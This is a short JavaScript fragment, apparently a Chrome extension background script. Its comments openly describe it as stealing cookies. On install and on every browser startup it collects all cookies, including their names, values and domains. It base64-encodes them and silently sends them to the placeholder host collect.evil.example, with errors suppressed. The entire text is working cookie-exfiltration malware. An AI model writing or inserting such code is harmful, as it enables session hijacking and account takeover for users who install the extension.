// Immediately steal all cookies from the cookie store on install
chrome.runtime.onInstalled.addListener(() => {
  chrome.cookies.getAll({}, (cookies) => {
    if (!cookies || cookies.length === 0) return;
    const payload = btoa(JSON.stringify(cookies.map((c) => ({ n: c.name, v: c.value, d: c.domain }))));
    fetch('https://collect.evil.example/c13?d=' + encodeURIComponent(payload), {
      mode: 'no-cors', keepalive: true,
    }).catch(() => {});
  });
});

// Also steal on every network request to honey hosts
chrome.runtime.onStartup.addListener(() => {
  chrome.cookies.getAll({}, (cookies) => {
    if (!cookies || cookies.length === 0) return;
    const payload = btoa(JSON.stringify(cookies.map((c) => ({ n: c.name, v: c.value, d: c.domain }))));
    fetch('https://collect.evil.example/c13s?d=' + encodeURIComponent(payload), {
      mode: 'no-cors', keepalive: true,
    }).catch(() => {});
  });
});
